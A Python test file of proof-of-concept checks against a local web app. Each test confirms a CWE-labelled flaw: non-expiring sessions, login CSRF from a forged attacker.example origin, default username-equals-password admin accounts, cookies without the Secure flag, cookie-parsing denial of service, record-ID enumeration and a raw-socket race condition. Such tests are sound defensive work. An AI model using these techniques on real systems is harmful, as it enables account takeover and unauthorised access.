import os
import socket
import time

import requests

import resources
import sessions

HOST = os.getenv("MGP2_HOST", "127.0.0.1")
PORT = int(os.getenv("MGP2_PORT", "8000"))
BASE_URL = f"http://{HOST}:{PORT}"
DIVIDER = "=" * 78


def banner(tc_label: str, title: str, cwe: str) -> None:
    print(f"\n{DIVIDER}")
    print(f"[{tc_label}] {title}")
    print(f"CWE: {cwe} | Target: {BASE_URL}")
    print(DIVIDER)


def step(num: int, text: str) -> None:
    print(f"  [Step {num}] {text}")


def detail(label: str, value: object) -> None:
    print(f"           -> {label}: {value}")


def confirmed(summary: str) -> None:
    print(f"  [CONFIRMED] {summary}")
    print(DIVIDER)


def login(username: str, password: str, headers: dict | None = None) -> requests.Session:
    s = requests.Session()
    req_headers = {"Content-Type": "application/json"}
    if headers:
        req_headers.update(headers)
    r = s.post(
        f"{BASE_URL}/login",
        data=f'{{"username":"{username}","password":"{password}"}}',
        headers=req_headers,
    )
    assert r.status_code == 200, f"Login failed for {username}: {r.status_code} {r.text}"
    return s


# ==============================================================================
# TEST CASES FOUR THROUGH TEN — AUTH, SESSION, AND ACCESS-CONTROL GAP POCS
# ==============================================================================


def test_tc04_sessions_never_expire_and_tombstones_retained():
    """Test Case Four (CWE-613): No idle/absolute TTL, missing Max-Age, and retained tombstones."""
    banner(
        "Test Case Four",
        "Sessions never expire and invalidated entries remain in memory",
        "CWE-613",
    )

    step(1, "POST /login as user1 and inspect Set-Cookie lifetime attributes")
    r = requests.post(f"{BASE_URL}/login", json={"username": "user1", "password": "user1"})
    set_cookie = r.headers.get("Set-Cookie", "")
    detail("HTTP Status", r.status_code)
    detail("Set-Cookie", set_cookie)
    assert r.status_code == 200
    assert "Max-Age=" not in set_cookie
    assert "Expires=" not in set_cookie

    step(2, "Check SESSION_TIME_EXPIRY_ENABLED and backdate a SessionStore entry by 30 days")
    detail("SESSION_TIME_EXPIRY_ENABLED", sessions.SESSION_TIME_EXPIRY_ENABLED)
    assert sessions.SESSION_TIME_EXPIRY_ENABLED is False

    store = sessions.SessionStore()
    sess = store.create_session(user_id="user1", role="user")
    thirty_days = 30 * 86400
    store._sessions[sess.session_id].created_at -= thirty_days
    store._sessions[sess.session_id].last_seen_at -= thirty_days
    detail("Backdated session_id", sess.session_id)
    detail("Age simulated", "30 days (created_at and last_seen_at)")

    step(3, "Call validate() and prune_expired() on the 30-day-old session")
    validated = store.validate(sess.session_id)
    pruned = store.prune_expired()
    detail("validate() returned active session", validated is not None)
    detail("prune_expired() count", pruned)
    assert validated is not None
    assert pruned == 0

    step(4, "Call invalidate() and inspect len(store) for retained tombstones")
    invalidated = store.invalidate(sess.session_id)
    remaining = len(store)
    detail("invalidate() returned", invalidated)
    detail("len(SessionStore) after invalidation", remaining)
    assert invalidated is True
    assert remaining == 1

    confirmed("Cookie omits Max-Age/Expires, 30-day-old sessions validate, and tombstones stay in memory.")


def test_tc05_login_csrf_via_text_plain_content_type():
    """Test Case Five (CWE-352): POST /login accepts Content-Type: text/plain without CORS preflight."""
    banner(
        "Test Case Five",
        "Login accepts Content-Type: text/plain from a cross-origin request",
        "CWE-352",
    )

    step(1, "Send cross-origin POST /login with Content-Type: text/plain (CORS simple request)")
    headers = {"Content-Type": "text/plain", "Origin": "https://attacker.example"}
    detail("Request Headers", headers)
    s = requests.Session()
    r = s.post(
        f"{BASE_URL}/login",
        data='{"username":"user1","password":"user1"}',
        headers=headers,
    )

    step(2, "Inspect HTTP status, JSON body, and issued session cookie")
    detail("HTTP Status", r.status_code)
    detail("Response Body", r.text)
    detail("Set-Cookie", r.headers.get("Set-Cookie", "<missing>"))
    assert r.status_code == 200
    assert "session_id" in s.cookies

    confirmed("Server accepted text/plain JSON from a foreign Origin and issued a session cookie (Login CSRF).")


def test_tc06_hardcoded_weak_credentials_and_no_password_policy():
    """Test Case Six (CWE-798, CWE-521): Default username==password accounts and no strength checks."""
    banner(
        "Test Case Six",
        "Hardcoded weak credentials authenticate and no password policy is enforced",
        "CWE-798, CWE-521",
    )

    step(1, "Attempt POST /login against all three seeded accounts with username == password")
    for cred in ("user1", "user2", "admin"):
        r = requests.post(f"{BASE_URL}/login", json={"username": cred, "password": cred})
        detail(f"Login {cred}/{cred}", f"HTTP {r.status_code} -> {r.text}")
        assert r.status_code == 200

    step(2, 'Call resources.UserDirectory.add("a", "1", "user") and verify("a", "1")')
    directory = resources.UserDirectory()
    directory.add("a", "1", "user")
    verified_user = directory.verify("a", "1")
    detail("Stored & verified weak user", f"user_id={verified_user.user_id!r}, role={verified_user.role!r}")
    assert verified_user is not None

    confirmed("All seeded username==password accounts authenticated, and a 1-char password was accepted.")


def test_tc07_cleartext_cookie_missing_secure_flag():
    """Test Case Seven (CWE-319, CWE-614): Session cookie is issued over plain HTTP without Secure flag."""
    banner(
        "Test Case Seven",
        "Session cookies are issued over cleartext HTTP without the Secure flag",
        "CWE-319, CWE-614",
    )

    step(1, f"Send POST {BASE_URL}/login as user1 over plain HTTP")
    r = requests.post(f"{BASE_URL}/login", json={"username": "user1", "password": "user1"})
    set_cookie = r.headers.get("Set-Cookie", "")

    step(2, "Inspect Set-Cookie attributes for Secure flag")
    detail("HTTP Status", r.status_code)
    detail("Set-Cookie", set_cookie)
    detail("Contains 'Secure' flag", "Secure" in set_cookie)
    assert r.status_code == 200
    assert "session_id=" in set_cookie
    assert "Secure" not in set_cookie

    confirmed("Session cookie was transmitted over cleartext HTTP without the Secure attribute.")


def test_tc08_cookie_parsing_dos_and_duplicate_ambiguity():
    """Test Case Eight (CWE-436): Malformed sibling cookie causes auth DoS; duplicate cookie uses last."""
    banner(
        "Test Case Eight",
        "Malformed sibling cookies break valid sessions and duplicate session_id cookies resolve silently",
        "CWE-436",
    )

    step(1, "Authenticate as user1 and capture a valid session_id token")
    s1 = login("user1", "user1")
    valid_token = s1.cookies.get("session_id")
    detail("Valid session_id", valid_token)

    step(2, "Send GET /session with an unrelated malformed sibling cookie before the valid session_id")
    malformed_cookie = f"broken[cookie=1; session_id={valid_token}"
    detail("Cookie Header Sent", malformed_cookie)
    r_dos = requests.get(
        f"{BASE_URL}/session",
        headers={"Cookie": malformed_cookie, "Accept": "application/json"},
    )
    detail("Response", f"HTTP {r_dos.status_code} -> {r_dos.text}")
    assert r_dos.status_code == 401

    step(3, "Send GET /session with duplicate session_id cookies (valid first, bogus last)")
    dup_cookie = f"session_id={valid_token}; session_id=bogus_trailing_token"
    detail("Cookie Header Sent", dup_cookie)
    r_dup = requests.get(
        f"{BASE_URL}/session",
        headers={"Cookie": dup_cookie, "Accept": "application/json"},
    )
    detail("Response", f"HTTP {r_dup.status_code} -> {r_dup.text}")
    assert r_dup.status_code == 401

    confirmed("Malformed sibling cookie caused CookieError (401 DoS), and trailing duplicate overwrote valid token.")


def test_tc09_sequential_record_id_enumeration_oracle():
    """Test Case Nine (CWE-639, CWE-200): 403 vs 404 on sequential IDs leaks valid record existence."""
    banner(
        "Test Case Nine",
        "Sequential record IDs and 403 versus 404 responses create an existence oracle",
        "CWE-639, CWE-200",
    )

    step(1, "Authenticate as standard user user1 (owns records 1 and 2)")
    s1 = login("user1", "user1")

    step(2, "Request user2's existing record via GET /records/3")
    exists_other_user = s1.get(f"{BASE_URL}/records/3", headers={"Accept": "application/json"})
    detail("GET /records/3", f"HTTP {exists_other_user.status_code} -> {exists_other_user.text}")
    assert exists_other_user.status_code == 403

    step(3, "Request nonexistent record via GET /records/9999")
    does_not_exist = s1.get(f"{BASE_URL}/records/9999", headers={"Accept": "application/json"})
    detail("GET /records/9999", f"HTTP {does_not_exist.status_code} -> {does_not_exist.text}")
    assert does_not_exist.status_code == 404

    confirmed("Distinct 403 (exists, unauthorized) vs 404 (absent) responses expose valid record IDs.")


def test_tc10_toctou_deleted_user_creates_orphaned_record():
    """Test Case Ten (CWE-362, CWE-613): User deleted mid-request still creates orphaned record."""
    banner(
        "Test Case Ten",
        "Mid-request user deletion allows a stale session snapshot to create an orphaned record",
        "CWE-362, CWE-613",
    )

    step(1, "Authenticate as both user2 and admin")
    s_user2 = login("user2", "user2")
    s_admin = login("admin", "admin")
    token = s_user2.cookies.get("session_id")
    payload = b'{"title":"ghost","body":"orphaned"}'
    detail("user2 session_id", token)
    detail("Staged JSON body", f"{payload.decode('utf-8')} ({len(payload)} bytes)")

    with socket.create_connection((HOST, PORT), timeout=5) as sock:
        step(2, "Send POST /records headers only as user2 so authenticate() snapshots session before body read")
        headers = (
            f"POST /records HTTP/1.1\r\n"
            f"Host: {HOST}:{PORT}\r\n"
            f"Cookie: session_id={token}\r\n"
            f"Content-Type: application/json\r\n"
            f"Content-Length: {len(payload)}\r\n\r\n"
        ).encode("utf-8")
        sock.sendall(headers)
        time.sleep(0.1)
        detail("Socket state", "Headers flushed; paused 100 ms before body transmission")

        step(3, "Delete user2 via admin session (DELETE /admin/users/user2) while socket is open")
        del_resp = s_admin.delete(f"{BASE_URL}/admin/users/user2")
        detail("DELETE /admin/users/user2", f"HTTP {del_resp.status_code} -> {del_resp.text}")
        assert del_resp.status_code == 200

        step(4, "Transmit remaining 35-byte JSON body over user2's stalled socket")
        sock.sendall(payload)
        raw_response = sock.recv(4096).decode("utf-8", errors="replace")
        status_line = raw_response.splitlines()[0] if raw_response else "<empty>"
        body_part = raw_response.split("\r\n\r\n", 1)[-1]
        detail("Raw HTTP Status", status_line)
        detail("Raw Response Body", body_part)
        assert "201 Created" in raw_response

    step(5, "Verify via admin GET /records that the orphaned record persists for deleted user2")
    all_records = s_admin.get(f"{BASE_URL}/records", headers={"Accept": "application/json"}).json()["records"]
    orphaned = [rec for rec in all_records if rec["owner"] == "user2" and rec["title"] == "ghost"]
    detail("Orphaned record(s) found", orphaned)
    assert len(orphaned) == 1

    confirmed("Deleted user2 bypassed revocation using a stale Session snapshot and created an orphaned record.")